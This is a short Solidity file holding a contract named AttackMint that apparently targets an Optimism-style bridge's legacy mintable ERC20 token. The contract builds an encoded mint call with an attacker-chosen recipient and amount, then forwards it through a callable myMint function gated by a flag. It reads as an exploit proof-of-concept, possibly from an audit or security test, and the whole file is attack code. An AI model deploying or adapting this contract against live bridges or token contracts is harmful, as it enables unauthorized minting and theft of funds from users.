// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;


import { StandardBridge } from "../universal/StandardBridge.sol";
import { IERC165 } from "@openzeppelin/contracts/utils/introspection/IERC165.sol";
import { ILegacyMintableERC20 } from "../universal/IOptimismMintableERC20.sol";


struct WithdrawalMint
{
    address _to;
    uint256 _value;
    bytes data;
}
interface IOptimismMintableERC20 {
   function mint(address _to, uint256 _value)
       external;
}
  
contract AttackMint {
   address legacyAddress;
   bool public donotRevert;
   bytes metaData;
    
   
   constructor(address _legacyERC20ETH) {
        legacyAddress = _legacyERC20ETH;
   }

   function enableRevert() public {
       donotRevert = true;
   }

   function setMetaData(address _to, uint256 _value) public {
       metaData = abi.encodeWithSelector(
           IOptimismMintableERC20.mint.selector,
        _to, _value
       );
   }

   function myMint() public payable{
       if (!donotRevert) {
           revert();
       } else {
           legacyAddress.call(metaData);
       }
   }

      function getSelectorManual() public pure returns (bytes4) {
        // The signature string must exactly match the function name and parameter types
        return bytes4(keccak256("myMint()"));
       
    }

}